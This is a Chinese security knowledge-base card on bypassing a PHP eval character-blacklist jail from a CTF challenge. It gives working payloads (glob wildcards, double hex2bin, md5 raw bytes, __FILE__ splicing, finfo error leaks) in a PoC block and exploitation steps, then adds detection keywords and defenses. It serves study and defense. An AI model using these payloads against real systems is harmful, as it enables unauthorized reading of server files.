---
id: web-php-rce-eval-jail-char-blacklist-file-read-primitives
title: PHP eval 字符黑名单 jail 的文件读取原语：glob 通配绕文件名、双 hex2bin 与 md5 原始字节构造被禁字符、getenv/__FILE__ 无引号拼串、finfo 构造报错泄文件内容
type: scenario
domain: web
path: web/php/rce
technique: php-eval-jail-char-blacklist-file-read
tags:
- php
- rce
- eval
- blacklist-bypass
- disable-functions
- glob
- hex2bin
- finfo
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1176
  verified_at: '2026-12-13T17:52:23+08:00'
  notes: 已对照原文全文与6张截图核对：逐级黑名单与 disable_functions 配置、glob 通配加 highlight_file、双 hex2bin 3261 列目录并读文件、md5 原始字节取星号加 gzfile、getenv HOME 与 __FILE__ 的 explode 与 implode 拼串、finfo 构造报错 offset 与 type 泄漏文件内容均与原文一致；已注明 PHP 8 裸常量报错与 display_errors 边界；未在本机复跑
url: /docs/web/php/rce/web-php-rce-eval-jail-char-blacklist-file-read-primitives/
draft: false
kb_aliases:
- PHP Jail 绕过
- eval 字符黑名单读文件
- 双 hex2bin 构造星号
- md5 原始输出取字符
- finfo 报错读文件
- getenv HOME 取斜杠
- __FILE__ explode 拼串
- highlight_file glob 通配
---

## 一句话结论

当入口把用户参数经正则黑名单过滤后 `eval()`，且逐级禁用命令/读文件函数与引号、点、斜杠、`$`、`a/c/s/z/_` 等字符时，仍有多条 PHP 原生原语可以读文件：`glob("fl*txt")` 通配符绕文件名限制后交给 `highlight_file`/`gzfile`；引号或字母被禁时用**双 hex2bin**（`bin2hex('*')='2a'` 含被禁的 `a`，再 `bin2hex` 得纯数字 `3261`，`hex2bin(hex2bin(3261))='*'`）或 **md5 原始输出**（`md5(39,1)[8] === '*'`）构造 `*`；无引号、无点、无斜杠时用 `getenv(HOME)[0]` 取 `/`、从 `__FILE__` 中 `explode` 出 `a` 和 `.`，再以 `implode` 加未定义常量拼出 `flag.txt`；`fileinfo` 扩展可用时 `new finfo(0, <目标文件>)` 把目标文件当 magic database 解析失败，Warning 会直接回显文件开头内容——在 `_` 和 `z` 都被禁、`highlight_file`/`print_r` 不可用的级别仍然有效。

## 原理

- **jail 模型**：题目把 CLI 参数 `implode` 成字符串，经 `preg_match` 黑名单后 `eval`。每一级递进禁用：命令/读文件函数名（open/exec/pass/system/require/include/file 等）、字符 `/`、`$`、`.`、引号、反引号、字母 `a`、`c`、`s`、`z`、下划线 `_`，并配合 `disable_functions=exec,passthru,shell_exec,system,proc_open,popen,curl_exec,...,readfile,require...,include...,file`。黑名单只匹配字面字符/函数名，而 PHP 的解码、通配、类型转换与错误信息都可以绕开字面匹配。
- **glob 通配绕文件名**：文件名中的 `flag`、`.`、`/` 被禁时不必写出真实路径——`glob("fl*txt")` 返回当前目录匹配的文件名数组，`[0]` 即 `flag.txt`（或绝对路径由 `glob` 结果携带）；再用未被禁用的读取函数 `highlight_file`、`gzfile`、`readfile` 等读取。若这些函数被 `disable_functions` 禁用，则需要下面的替代原语。
- **双 hex2bin 构造被禁字符**：glob 需要 `*`，而引号可能被禁，需要函数返回值来构造。`bin2hex('*') = '2a'` 含有被禁字母 `a`；再做一次十六进制编码 `bin2hex('2a') = '3261'` 只剩数字，`hex2bin('3261') = '2a'`、`hex2bin('2a') = '*'`，即 `hex2bin(hex2bin(3261))` 不出现任何字母即得到 `*`。
- **md5 原始输出取字符**：`md5($i, true)` 返回 16 字节原始摘要，其字节是可控的"字符池"。原文遍历发现 `md5(39,1)[8] === '*'`，于是 `glob(md5(39,1)[8])` 等价于 `glob('*')`，同样不写引号、不写被禁字母。
- **无引号/无点/无斜杠拼串**：`getenv(HOME)[0]` 取环境变量 `HOME`（如 `/home/level4`）的首字符 `/`；`__FILE__` 的值包含当前路径与 `eval()'d code` 片段，`explode(getenv(HOME)[0], __FILE__)` 得到 `["", "home", "level4", "jail.php(14) : eval()'d code"]`，其中 `[3][1]='a'`、`[3][4]='.'`；`implode(explode(...)[0], ['fl','a','g','.','t','x','t'])` 用空字符串（`[0]` 为 `""`）作 glue 拼出 `flag.txt`。裸词 `fl`、`g`、`t`、`x`、`t` 在 PHP 7 中作为未定义常量被当作同名字符串（伴随 Notice），从而无需引号写出字符串片段——PHP 8 起未定义常量抛 Error，此写法失效。
- **finfo 构造错误信息泄文件**：`finfo` 构造函数第二参数是 magic database 文件路径，构造时会读取并解析该文件；把目标文件（如 `flag.txt`）传进去，解析失败，PHP Warning 会带上从文件中读到的内容片段（`offset 'FLAG-...' invalid`、`type 'FLAG-...' invalid`、`Failed to load magic database at '...'`）。这形成一条不依赖 `readfile/highlight_file` 且函数名不含被禁字符（`finfo` 无 `_`、无 `a/c/s/z`）的文件读取原语，`disable_functions` 与 `_` 黑名单都拦不住；前提是 `display_errors` 开启且 `fileinfo` 扩展可用。
- **早期级别的其它原语**：反引号运算符等价 `shell_exec`，`print `more *`` 可直接读目录文件；`popen('vim',w); r flag.txt` 借交互式 vim 读文件（popen 未被禁用时）；这些都是函数禁用前/字符黑名单较轻时的替代路径。

## 触发条件

- 存在 `eval($userInput)`，前面只有正则黑名单（匹配函数名与部分字符），`disable_functions` 禁用常见命令/文件函数。
- 目标目录下文件名可被通配符命中（如 `flag.txt`），且当前工作目录可读。
- 双 hex2bin / md5 原始输出所需函数未被禁用；或 `fileinfo` 扩展可用且错误回显开启（finfo 原语）。
- PHP 版本 < 8（未定义常量当字符串）时无引号常量拼串可用；PHP 8 下需改用 `('fl')`、字符串函数等其它构造。
- 响应/日志中能看到 PHP Notice/Warning（finfo 泄漏依赖报错回显）。

## 利用步骤

1. 逐级梳理黑名单字符与被禁函数，确认 `eval`、`glob`、`hex2bin`、`md5`、`getenv`、`fileinfo` 等是否可用。
2. 最简：`echo(file_get_contents('flag.txt'));`（未禁函数与引号时）或 `highlight_file(glob("fl*txt")[0]);`（文件名/点被禁、引号可用）。
3. 引号或字母 `a` 被禁需要 `*` 时：先 `print_r(glob(hex2bin(hex2bin(3261))));` 列目录，再 `highlight_file(glob(hex2bin(hex2bin(3261)))[0]);`；也可用 `md5(39,1)[8]` 代替 `*`。
4. 引号、点、斜杠、`a/c/s` 均被禁时：用 `implode(explode(getenv(HOME)[0],__FILE__)[0], [fl,explode(getenv(HOME)[0],__FILE__)[3][1],g,explode(getenv(HOME)[0],__FILE__)[3][4],t,x,t])` 拼出 `flag.txt` 再交给 `highlight_file`。
5. 读文件函数与 `_`/`z` 均被禁时：`new Finfo(0, glob(hex2bin(hex2bin(3261)))[0]);`，从 Warning 的 `offset/type` 信息中读取文件内容。
6. 结合回显或报错选择路径；必要时用 gzfile/print_r 等替代输出函数。

## PoC

```php
// 1) 文件名/斜杠被禁：glob 通配
highlight_file(glob("fl*txt")[0]);

// 2) 引号/字母 a 被禁：双 hex2bin 构造 *
print_r(glob(hex2bin(hex2bin(3261))));
highlight_file(glob(hex2bin(hex2bin(3261)))[0]);

// 3) 用 md5 原始输出第 8 字节（=== '*'）构造通配
print_r(gzfile(glob(md5(39,1)[8])[0]));

// 4) 无引号/点/斜杠：getenv(HOME)[0] 取 '/'，__FILE__ 取 'a'/'.'，implode 拼接
highlight_file(implode(explode(getenv(HOME)[0],__FILE__)[0], [fl,explode(getenv(HOME)[0],__FILE__)[3][1],g,explode(getenv(HOME)[0],__FILE__)[3][4],t,x,t]));

// 5) 读文件函数与下划线被禁：finfo 构造报错携带文件内容
new Finfo(0,glob(hex2bin(hex2bin(3261)))[0]);
```

finfo 输出形态（原文）：`PHP Notice: finfo::finfo(): Warning: offset 'FLAG-...' invalid` / `type 'FLAG-...' invalid`，随后 `Failed to load magic database at '/home/level5/flag.txt'`。说明：按原文各级 payload 与输出截图整理，未在本机复跑；`md5(39,1)[8]`、未定义常量、finfo 报错格式均依赖 PHP 版本与配置。

## 变体与关联

- **被禁函数名/字符串构造**：`chr()` 拼接函数名走变量函数见 [[web-php-rce-chr-concat-variable-function-blacklist-bypass]]；`base64_decode` 裸常量 + 大小写拼接见 [[web-php-rce-base64decode-bareword-case-concat-filter-bypass]]；`hex2bin(session_id())` 承载任意代码见 [[web-php-rce-hex2bin-session-id-code]]。
- **无字母数字 eval**：短标签 + 反引号 + glob 上传临时文件见 [[web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload]]；本卡是其"字符黑名单 + disable_functions"方向，重点在文件读取原语而非命令执行。
- **其他读文件原语**：`glob` 匹配临时文件/路径的用法见 [[web-php-rce-command-glob-tmp-upload-charclass-source]]；`fileinfo` 报错泄漏是独立于文件函数权限的侧信道，审计 PHP jail 时应检查 `display_errors` 与 `fileinfo`。
- **边界**：`display_errors=Off` 时 finfo 原语失效；PHP 8 下裸常量抛错；`glob` 受 `open_basedir` 限制；`disable_functions` 对 `hex2bin`/`md5`/`getenv`/`finfo` 默认不禁；通配符可能命中多个文件，取 `[0]` 前应先 `print_r` 确认。

## 检测与防御

- 根本修复：不要把用户输入交给 `eval`/`assert`；确有表达式需求用白名单 DSL/沙箱，黑名单字符与函数不是安全边界。
- 运行时：关闭 `display_errors`（避免 finfo 等 Warning 泄漏文件内容）；`open_basedir` 限制可读目录；`disable_functions` 作为纵深之一但不可依赖；生产禁用 `eval` 与不必要的主机文件读取。
- 检测：eval 参数中出现 `glob`、`hex2bin`、`md5(`、`getenv`、`__FILE__`、`finfo`、`highlight_file` 等组合，大量 PHP Notice/Warning，异常目录枚举与文件读取行为。
